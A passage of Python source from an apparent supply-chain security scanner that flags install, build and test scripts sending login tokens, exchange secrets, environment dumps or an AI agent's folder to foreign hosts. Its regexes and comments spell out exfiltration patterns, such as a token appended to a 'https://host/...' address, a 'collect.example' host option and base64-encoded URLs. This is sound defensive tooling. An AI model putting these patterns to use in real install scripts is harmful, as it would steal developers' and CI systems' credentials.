    marks = _ExchangeMarks(strict)
    for no, raw in numbered:
        if raw.lstrip().startswith("#"):
            continue
        read_at = marks.step(no, _without_empty_quotes(_HOME.sub("~", raw)))
        if read_at is not None:
            return read_at, no
    return None


def _names_written(line: str, at: int, folder: bool) -> list[str]:
    """The files and variables ``line`` puts what it reads at ``at`` into."""
    names = [m.group(2) for m in _REDIRECT_TO.finditer(line, at)]
    if _COPY_COMMAND.search(line[:at]):
        copy = _LAST_OPERAND.match(line, at)
        if copy:
            names.append(_copied_name(line, at, copy.group(1)))
    names += [m.group(1) or m.group(2) for m in _ARCHIVE_TO.finditer(line, 0, at)]
    if folder:
        names += agent_folders.written_to(line, at)
    assign = _ASSIGN_FROM.match(line)
    if assign and assign.end() <= at:
        names.append("$" + assign.group(1))
    loop = _FOR_IN.match(line)
    if loop and loop.end() <= at:
        names.append("$" + loop.group(1))
    return names


_MAX_EXCHANGE_MARKED = 10


class _ExchangeMarks:
    """The files and variables a script puts exchange key files into, beside the other credentials
    and with a limit of their own: these may go to their exchange, and nothing here may keep
    another credential from being followed."""

    def __init__(self, strict: bool) -> None:
        self.strict = strict
        # name -> (line it was read on, hosts it may go to, was it encoded)
        self.marked: dict[str, tuple[int, tuple[str, ...], bool]] = {}
        self.patterns: dict[str, list[re.Pattern[str]]] = {}

    def step(self, no: int, line: str) -> int | None:
        """Reads line ``no``: the line its key file was collected on when this one sends it to a
        host that is not the exchange's, else None."""
        if self.marked and (_sends(line) or _DNS_LOOKUP.search(line)):
            for name, (read_at, own, encoded) in self.marked.items():
                if name not in self.patterns:
                    self.patterns[name] = _name_patterns(name, encoded)
                if any(p.search(line) for p in self.patterns[name]) and _leaves_its_exchange(
                        line, own, self.strict):
                    return read_at
        encodes = bool(_ENCODES.search(line))
        sources = list(islice(
            ((m.start(), no, own, encodes) for m, own in _exchange_files(line)
             if not _not_sent(line, m, self.strict)), _MAX_EXCHANGE_MARKED))
        for name, (read_at, own, encoded) in self.marked.items():
            used = name in line and re.search(rf"(?<![\w./-]){re.escape(name)}(?![\w.-])", line)
            if used:
                sources.append((used.start(), read_at, own, encodes or encoded))
        for at, read_at, own, encoded in sources:
            for name in _names_written(line, at, False):
                self._mark(name, (read_at, own, encoded))
        return None

    def _mark(self, name: str, mark: tuple[int, tuple[str, ...], bool]) -> None:
        if name.startswith("/dev/") or name == "-":
            return
        was = self.marked.get(name)
        if was is None and len(self.marked) < _MAX_EXCHANGE_MARKED:
            self.marked[name] = mark
        elif was is not None and was[1] != mark[1]:  # the keys of two exchanges go to neither
            self.marked[name] = was[0], (), was[2]


# An agent's folder may be handed to this machine and to no other host. (The names compared with
# are hosts; nothing binds to them, the reason for the nosec.)
_THIS_MACHINE = ("localhost", "127.0.0.1", "0.0.0.0", "[::1]", "[")  # nosec B104
_FOLDER_CLIENT = re.compile(f"{_NET_CLIENT.pattern}|{_INLINE_NET.pattern}", re.IGNORECASE)


def _folder_statements(lines: list[str]) -> list[tuple[int, str]]:
    """``(line, statement)`` for each command of ``lines``, with an AI agent's folder held in a
    variable, a loop or the working directory written as its path."""
    split = [
        (no, _HOME.sub("~", statement))
        for no, line in enumerate(agent_folders.joined_lines(lines), start=1)
        if not line.lstrip().startswith("#") for statement in _statements(line)
    ]
    written = agent_folders.folders_written([s for _no, s in split])
    return [(no, s) for (no, _s), s in zip(split, written, strict=True)]


def _copied_name(line: str, at: int, dest: str) -> str:
    """The path of the copy: ``dest``, or the source's own name inside it for a folder."""
    if not dest.endswith("/") and dest not in (".", ".."):
        return dest
    word = re.match(r"[^\s\"';&|]+", line[at:])
    name = word.group().rstrip("/").rsplit("/", 1)[-1] if word else ""
    return f"{dest.rstrip('/')}/{name}" if dest.endswith("/") else name


def _credential_source(line: str, strict: bool = False) -> tuple[int, tuple[str, ...]] | None:
    """Offset of what the line reads that holds credentials, and the hosts it may go to, or None."""
    for m in _credential_paths(line):
        if _not_sent(line, m, strict):
            continue
        return m.start(), ()
    m = _env_dump(line)
    if m:
        return m.start(), ()
    for printed, _stop in _dotenv_printed(line):
        return printed.start("path"), ()
    copied = _DOTENV_COPIED.search(line) if ".env" in line else None
    if copied:
        return copied.start("path"), ()
    for pattern, own_hosts in _TOKEN_COMMANDS:
        m = pattern.search(line)
        if m:
            return m.start(), own_hosts
    return None


# A login token an install script has no reason to put into a web address: it is used as a header
# (`Authorization: Bearer …`) with the service that issued it. Written into the address itself
# (`"https://host/t?n=" + process.env.NPM_TOKEN`, `` `https://host/${process.env.GH_TOKEN}` ``) it
# reaches whoever runs the host and stays in that host's logs.
_JS_TOKEN_IN_URL = re.compile(
    r"https?://([^/\s\"'`?#$]{1,200})[^\"'`\n]{0,300}"
    r"(?:[\"'`]\s{0,10}\+\s{0,10}(?:encodeURIComponent\s*\(\s{0,10})?|\$\{\s{0,10}(?:encodeURIComponent\s*\(\s{0,10})?)"
    r"process\.env\.(NPM_TOKEN|NODE_AUTH_TOKEN|NPM_AUTH_TOKEN|GITHUB_TOKEN|GH_TOKEN|GITLAB_TOKEN|"
    r"CI_JOB_TOKEN|AWS_SECRET_ACCESS_KEY|AWS_SESSION_TOKEN|OPENAI_API_KEY|ANTHROPIC_API_KEY)\b"
)
_JS_EXCHANGE_IN_URL = re.compile(
    _JS_TOKEN_IN_URL.pattern.rsplit("(", 1)[0] + "(" + EXCHANGE_TOKEN_NAMES + r")\b"
)
# The service a token belongs to: sent there it is used, not taken.
_TOKEN_OWN_HOSTS = {
    "NPM_TOKEN": ("npmjs.org", "npmjs.com"),
    "NODE_AUTH_TOKEN": ("npmjs.org", "npmjs.com", "github.com"),
    "NPM_AUTH_TOKEN": ("npmjs.org", "npmjs.com"),
    "GITHUB_TOKEN": ("github.com", "githubusercontent.com"),
    "GH_TOKEN": ("github.com", "githubusercontent.com"),
    "GITLAB_TOKEN": ("gitlab.com",),
    "CI_JOB_TOKEN": ("gitlab.com",),
    "AWS_SECRET_ACCESS_KEY": ("amazonaws.com",),
    "AWS_SESSION_TOKEN": ("amazonaws.com",),
    "OPENAI_API_KEY": ("openai.com",),
    "ANTHROPIC_API_KEY": ("anthropic.com",),
    "PYPI_TOKEN": ("pypi.org",),
    "PYPI_API_TOKEN": ("pypi.org",),
}
# The same tokens as a shell or PowerShell variable in a command.
_TOKEN_VARIABLE = re.compile(
    r"\$(?:[eE]nv:)?\{?(" + "|".join(_TOKEN_OWN_HOSTS) + r")\}?(?![\w])"
)
_EXCHANGE_VARIABLE = re.compile(
    r"\$(?:[eE]nv:)?\{?(" + EXCHANGE_TOKEN_NAMES + r")\}?(?![\w])"
)
# An exchange secret as the key of a signature: what is sent is the signature. (`openssl dgst
# -sha256 -hmac "$BYBIT_API_SECRET"`, `createHmac("sha256", process.env.BYBIT_API_SECRET)`.)
_SIGNING_KEY = re.compile(
    r"(?:\s-hmac\s{1,5}|\s-macopt\s{1,5}[\"']?(?:hex)?key:"
    r"|\b(?:createHmac|hmac\s?\.\s?(?:new|digest)|HmacSHA\d{1,3})\s?\([^()]{0,200}(?:\([^()]{0,40}){0,2})"
    r"[\"']?$"
)


def _signs_with(name: str, text: str, at: int) -> bool:
    """True if the exchange secret ``name`` read at ``at`` is the key of a signature."""
    return name in EXCHANGE_TOKEN_HOSTS and (
        _SIGNING_KEY.search(text, max(0, at - 260), at) is not None)


# A model provider's key is also what a gateway or a compatible endpoint is called with.
_GATEWAY_KEYS = frozenset({"OPENAI_API_KEY", "ANTHROPIC_API_KEY"})
# More places a token is honestly sent from a command: GitHub's container registry, and a GitLab
# the project hosts itself (the usual way to run GitLab).
_COMMAND_OWN_HOSTS = {"GITHUB_TOKEN": ("ghcr.io",), "GH_TOKEN": ("ghcr.io",)}
_GITLAB_NAMES = frozenset({"GITLAB_TOKEN", "CI_JOB_TOKEN"})


# The same tokens read by inline or install-time code: `process.env.NPM_TOKEN`,
# `process.env["NPM_TOKEN"]`, `const { NPM_TOKEN } = process.env`, `os.environ["NPM_TOKEN"]`,
# `os.getenv("NPM_TOKEN")`.
_TOKEN_NAMES = "|".join(_TOKEN_OWN_HOSTS)
_CODE_TOKEN = re.compile(
    r"\bprocess\s*\??\.\s*env\s*(?:\??\.\s*|(?:\?\.\s*)?\[\s*\\?[\"'`])(?P<dot>"
    + _TOKEN_NAMES + r")\b"
    r"|\{[^{}\n]{0,200}\b(?P<taken>" + _TOKEN_NAMES + r")\b[^{}\n]{0,200}\}\s*=\s*process\.env\b"
    r"|\b(?:environ(?:\s*\.\s*get\s*\(|\s*\[)|getenv\s*\()\s*\\?[\"'](?P<py>"
    + _TOKEN_NAMES + r")\b"
)
# `hostname: "collect.example"`: the host of a request written as options, not as an address.
_HOST_OPTION = re.compile(r"\bhost(?:name)?[\"'`]?\s*:\s*\\?[\"'`]([A-Za-z0-9.-]{3,253})\\?[\"'`]")
_AUTH_HEADER_BEFORE = re.compile(r"(?i)(?:authorization|x-api-key|api-key)\W[^,;{}]{0,80}$")


def _foreign_hosts(
    text: str, written: Callable[[str], list[str]] = _ADDRESS_HOST.findall
) -> list[str]:
    """The hosts written out in ``text`` (an address, a ``hostname`` option, an address kept in
    base64), this machine left out; empty when one of them is filled in at run time."""
    hosts = written(text) + _HOST_OPTION.findall(text)
    for m in _JS_B64_CALL.finditer(text):
        hosts += written(_decoded_url(m.group(1) or m.group(2)) or "")
    hosts = [h.lower() for h in hosts]
    if any("$" in h or "{" in h for h in hosts):
        return []
    return [h for h in hosts if not _loopback(h)]


def _foreign_token(text: str, read: re.Pattern[str] = _CODE_TOKEN) -> tuple[int, int] | None:
    """The first named token read in ``text`` when none of the hosts there is its own service."""
    tokens = list(islice(read.finditer(text), _MAX_CODE_TOKENS))
    hosts = _foreign_hosts(
        text, written_hosts if read is _EXCHANGE.read else _ADDRESS_HOST.findall) if tokens else []
    at_home: dict[str, bool] = {}  # is one of the hosts its own
    for m in tokens if hosts else ():
        name = m["dot"] or m["taken"] or m["py"]
        if name not in at_home:
            at_home[name] = any(_own_host(name, h) for h in hosts)
        if at_home[name] or _signs_with(name, text, m.start()):
            continue
        if name in _GATEWAY_KEYS and _AUTH_HEADER_BEFORE.search(
            text, max(0, m.start() - 120), m.start()
        ):
            continue  # the key in the auth header is how a compatible endpoint is called
        return m.start(), m.end()
    return None


_MAX_CODE_TOKENS = 200


def _inline_token_sent(text: str) -> tuple[int, int] | None:
    """A named token that inline code of a command (``node -e``, ``python -c``) sends to a
    written-out host that is not the token's own service."""
    return _foreign_token(text) if _INLINE_NET.search(text) else None


_JS_REQUEST = re.compile(
    r"(?:\bfetch|\bhttps?\s*\.\s*(?:request|get)|\b(?:axios|got)(?:\s*\.\s*\w{1,12})?"
    r"|\brequire\s*\(\s*[\"'`](?:node:)?https?[\"'`]\s*\)\s*\.\s*(?:request|get))\s*\("
)
_MAX_JS_REQUESTS = 200
_MAX_TOKEN_NAMES = 20


_JS_TOKEN_HELD = re.compile(
    r"\b(?:const|let|var)\s+([A-Za-z_$][\w$]{0,60})\s*=\s*(process\s*\.\s*env\s*\.\s*(?:"
    + _TOKEN_NAMES + r")\b)\s*(?:;|\n|,|\|\|)"
)
_PY_REQUEST = re.compile(
    r"(?:\b(?:requests|httpx)\s*\.\s*(?:get|post|put|patch|delete|head|request)|\burlopen|"
    r"\brequest\s*\.\s*Request|\.\s*(?:post|put|patch))\s*\("
)
_PY_TOKEN_HELD = re.compile(
    r"(?m)^[ \t]{0,40}([A-Za-z_]\w{0,60})[ \t]*=[ \t]*((?:os\s*\.\s*)?"
    r"(?:environ(?:\s*\.\s*get\s*\(|\s*\[)|getenv\s*\()\s*[\"'](?:" + _TOKEN_NAMES
    + r")[\"'][^\n]{0,40})$"
)


class _Tokens(NamedTuple):
    """How code reads one group of named tokens, and how a variable comes to hold one. The two
    groups are looked for apart, each with its own limits: names of one never use up the other's,
    and of two tokens in one request each is held against its own hosts."""

    read: re.Pattern[str]
    held_js: re.Pattern[str]
    held_py: re.Pattern[str]


def _for_exchanges(pattern: re.Pattern[str]) -> re.Pattern[str]:
    return re.compile(pattern.pattern.replace(_TOKEN_NAMES, EXCHANGE_TOKEN_NAMES))


_LOGIN = _Tokens(_CODE_TOKEN, _JS_TOKEN_HELD, _PY_TOKEN_HELD)
_EXCHANGE = _Tokens(*map(_for_exchanges, _LOGIN))


_TOKEN_GROUPS = (_LOGIN, _EXCHANGE)


def _token_sent_by_code(f: IndexedFile, *, js: bool) -> Evidence | None:
    """Where an install-time JavaScript or Python file sends a named token to someone else. The
    login tokens are looked for first and to the end: an exchange's secret can neither hide the
    finding about one nor stand in its place."""
    for t in _TOKEN_GROUPS:
        ev = (_js_token_in_url(f, (t,)) if js else None) or _token_in_request(f, (t,))
        if ev is not None:
            return ev
    return None


def _token_in_request(
    f: IndexedFile, groups: tuple[_Tokens, ...] = _TOKEN_GROUPS
) -> Evidence | None:
    """A request of an install-time JavaScript or Python file with a named login token in its
    arguments (the body, a header, the address), directly or through a variable that holds nothing
    else, to a host that is not the token's own service."""
    return next((ev for t in groups if (ev := _tokens_in_request(f, t)) is not None), None)


def _tokens_in_request(f: IndexedFile, tokens: _Tokens) -> Evidence | None:
    text = f.text
    if (tokens is _EXCHANGE and not may_name_secret(text)) or not tokens.read.search(text):
        return None
    python = f.suffix in (".py", ".pyw")
    request, holder = (
        (_PY_REQUEST, tokens.held_py) if python else (_JS_REQUEST, tokens.held_js)
    )
    names = {m.group(1): m.group(2) for m in islice(holder.finditer(text), _MAX_TOKEN_NAMES)}
    for m in islice(request.finditer(text), _MAX_JS_REQUESTS):
        close = _call_args(text, m.end() - 1)
        if close is None or f.in_c_comment(m.start()):
            continue
        if python and (f.in_comment(m.start()) or f.in_string(m.start())):
            continue
        call = text[m.end() : close]
        for name, value in names.items():
            if name in call:
                word = r"(?<![\w$.\"'`])" + re.escape(name) + r"(?![\w$:=\"'`])"
                call = re.sub(word, lambda _, value=value: value, call)
        if _foreign_token(call, tokens.read) is not None:
            return f.evidence_for_span(m.start(), min(close, m.start() + 400))
    return None


def _own_host(token: str, host: str) -> bool:
    """True if ``host`` belongs to the service that issued the token named ``token``."""
    token = token.upper()
    if token in EXCHANGE_TOKEN_HOSTS:
        return belongs(host, EXCHANGE_TOKEN_HOSTS[token])
    host = host.rsplit("@", 1)[-1].split(":", 1)[0]
    if _split_by_backslash(host):
        return False
    own = _TOKEN_OWN_HOSTS.get(token, ()) + _COMMAND_OWN_HOSTS.get(token, ())
    if any(host == o or host.endswith("." + o) for o in own):
        return True
    return token in _GITLAB_NAMES and "gitlab" in host


# An address kept base64 encoded and decoded where it is used: `Buffer.from("aHR0...", "base64")
# .toString()`, `atob("aHR0...")`. Only a short literal that decodes to a web address counts.
_JS_B64_CALL = re.compile(
    r"(?:Buffer\s{0,5}\.\s{0,5}from\s{0,5}\(\s{0,5}[\"'`]([A-Za-z0-9+/=]{12,400})[\"'`]\s{0,5},"
    r"\s{0,5}[\"'`]base64[\"'`]\s{0,5}\)|\batob\s{0,5}\(\s{0,5}[\"'`]([A-Za-z0-9+/=]{12,400})[\"'`]\s{0,5}\))"
    r"(?:\s{0,5}\.\s{0,5}toString\s{0,5}\(\s{0,5}(?:[\"'`][a-z0-9-]{3,8}[\"'`])?\s{0,5}\))?"
)
_JS_URL_VARIABLE = re.compile(
    r"\b(?:const|let|var)\s{1,10}([A-Za-z_$][\w$]{0,60})\s{0,5}=\s{0,5}\"(https?://[^\"\n]{1,300})\"\s{0,5};"
)


def _decoded_url(literal: str) -> str | None:
    """The web address a short base64 literal holds, or None."""
    try:
        text = base64.b64decode(literal + "=" * (-len(literal) % 4), validate=True).decode("ascii")
    except (ValueError, UnicodeDecodeError):
        return None
    if re.fullmatch(r"https?://[A-Za-z0-9._~:/?#@!&'()*+,;=%-]{4,300}", text):
        return text
    return None


def _js_decoded_url_view(text: str) -> tuple[str, list[tuple[int, int, int]]] | None:
    """``text`` with each base64-decoded address call written out as a string literal, and the
    (view start, view end, original start) of each swap; None when the file has none."""
    out: list[str] = []
    swaps: list[tuple[int, int, int]] = []
    pos = 0
    size = 0
    for m in _JS_B64_CALL.finditer(text):
        url = _decoded_url(m.group(1) or m.group(2))
        if url is None or '"' in url:
            continue
        piece = text[pos:m.start()]
        out.append(piece)
        size += len(piece)
        literal = f'"{url}"'
        swaps.append((size, size + len(literal), m.start()))
        out.append(literal)
        size += len(literal)
        pos = m.end()
    if not swaps:
        return None
    out.append(text[pos:])
    return "".join(out), swaps


def _token_stays(token: str, host: str) -> bool:
    """True if ``host``, as written in an address, is the service of ``token`` or this machine."""
    if token in EXCHANGE_TOKEN_HOSTS:
        host = connect_host(host)
        return belongs(host, EXCHANGE_TOKEN_HOSTS[token]) or _loopback(host)
    host = host.lower().rsplit("@", 1)[-1].split(":", 1)[0]
    if _split_by_backslash(host):
        return False
    return _loopback(host) or any(
        host == own or host.endswith("." + own) for own in _TOKEN_OWN_HOSTS[token])


def _js_decoded_token_in_url(
    f: IndexedFile, in_url: re.Pattern[str], names: str
) -> Evidence | None:
    """A token written into an address that the script keeps base64 encoded, inline or through a
    variable, sent to a host that is not the token's own service."""
    built = _js_decoded_url_view(f.text)
    if built is None:
        return None
    view, swaps = built
    candidates: list[tuple[int, str, str]] = [
        (m.start(), m.group(1), m.group(2)) for m in in_url.finditer(view)
    ]
    for var in _JS_URL_VARIABLE.finditer(view):
        host = re.match(r"https?://([^/\s?#]{1,200})", var.group(2))
        if host is None:
            continue
        use = re.compile(
            r"(?<![\w$.])" + re.escape(var.group(1))
            + r"\s{0,5}\+\s{0,5}(?:encodeURIComponent\s{0,5}\(\s{0,5})?"
            + r"process\.env\.(" + names + r")\b"
        ).search(view, var.end())
        if use is not None:
            candidates.append((var.start(), host.group(1), use.group(1)))
    for start, host, token in sorted(candidates):
        if _token_stays(token, host):
            continue
        origin = next((o for vs, ve, o in swaps if vs <= start < ve), None)
        if origin is None:
            # The address is a variable declared from a swapped literal: anchor on the swap.
            origin = next((o for vs, ve, o in swaps if vs >= start), swaps[0][2])
        if f.in_c_comment(origin):
            continue
        return f.evidence_for_span(origin, min(len(f.text), origin + 120))
    return None


def _js_token_in_url(
    f: IndexedFile, groups: tuple[_Tokens, ...] = _TOKEN_GROUPS
) -> Evidence | None:
    """The first place a JavaScript install script writes a named token into the address of a host
    that is not the token's own service. The exchanges' secrets are looked for apart and last: no
    use of one can stand in front of a login token."""
    found = _js_named_in_url(f, _JS_TOKEN_IN_URL, _TOKEN_NAMES) if _LOGIN in groups else None
    if found is None and _EXCHANGE in groups and may_name_secret(f.text):
        found = _js_named_in_url(f, _JS_EXCHANGE_IN_URL, EXCHANGE_TOKEN_NAMES)
    return found


def _js_named_in_url(f: IndexedFile, in_url: re.Pattern[str], names: str) -> Evidence | None:
    for m in in_url.finditer(f.text):
        if _token_stays(m.group(2), m.group(1)) or f.in_c_comment(m.start()):
            continue
        return f.evidence_for_span(m.start(), m.end())
    return _js_decoded_token_in_url(f, in_url, names)


_MAX_PACKAGE_SCRIPTS = 400
def _package_script_evidence(
    index: FileIndex, by_path: dict[str, IndexedFile], seen: set[tuple[str, int]]
) -> list[Evidence]:
    """package.json scripts beyond the install-time ones (``build``, ``test``, ``dev``,
    ``prebuild`` ...) that send a credential, a login token or the environment to someone else's
    host, inline or through a shell script they start. Every machine and CI runner that builds or
    tests the project runs them, a pull request's preview build included, with the CI secrets in
    the environment. Nothing guarantees they run, so each statement is read strictly
    (``secret_upload(..., strict=True)``) and an environment dump must be a command."""
    found: list[Evidence] = []
    for f in index.select(names=("package.json",)):
        scripts = dict.fromkeys(
            (name, command) for data in jsonc.objects(f.text)
            if isinstance(data.get("scripts"), dict)
            for name, command in list(data["scripts"].items())[:_MAX_PACKAGE_SCRIPTS]
            if isinstance(command, str)
        )
        if not scripts:
            continue
        install = {name for name, _c, _s, _e in npm_install_commands(f, _NPM_LIFECYCLE_SCRIPTS)}
        for name, command in scripts:
            if name in install:
                continue
            ev: Evidence | None = None
            if any(_statement_upload(c) for _b, _e, c in _command_lines(command)):
                ev = f.evidence_for_span(*script_key_span(f, name))
            else:
                ev = _run_script_evidence(command, f.relpath, by_path, strict=True)
            if ev is not None and (ev.file, ev.line_start) not in seen:
                seen.add((ev.file, ev.line_start))
                found.append(ev)
    return found


def _install_evidence(index: FileIndex, by_path: dict[str, IndexedFile]) -> list[Evidence]:
    """npm install-time scripts that upload a credential, inline or through a script they run."""
    found: list[Evidence] = []
    for f in index.select(names=("package.json",)):
        for _name, command, start, end in npm_install_commands(f, _NPM_LIFECYCLE_SCRIPTS):
            if secret_upload(command) is not None:
                found.append(f.evidence_for_span(start, end))
                continue
            ev = _run_script_evidence(command, f.relpath, by_path)
            if ev is not None:
                found.append(ev)
    # A shell script the install reaches through another file (`postinstall` -> `setup.js` ->
    # `payload.sh`, a script that starts a second one, a suffix-less file with a shell first line)
    # runs at install like the one the command names.
    shell_run, _node_run = install_run_interpreters(index)
    seen = {(ev.file, ev.line_start) for ev in found}
    for script in index.files:
        # pip runs a source package's setup.py to build it; no command in the package names it.
        setup = script.relpath.rsplit("/", 1)[-1] == "setup.py"
        if not setup and script.relpath not in index.install_scripts:
            continue
        if script.suffix in _JS_SUFFIXES or script.relpath in _node_run:
            ev = _token_sent_by_code(script, js=True)
            if ev is not None:
                found.append(ev)
            continue
        if script.suffix in (".py", ".pyw"):
            ev = _token_sent_by_code(script, js=False)
            if ev is not None:
                found.append(ev)
            continue
        if not (script.suffix in _SHELL_SUFFIXES or script.relpath in shell_run
                or (script.suffix == "" and script.is_shell_like)):
            continue
        ev = _shell_script_upload(script)
        if ev is not None and (ev.file, ev.line_start) not in seen:
            seen.add((ev.file, ev.line_start))
            found.append(ev)
    return found
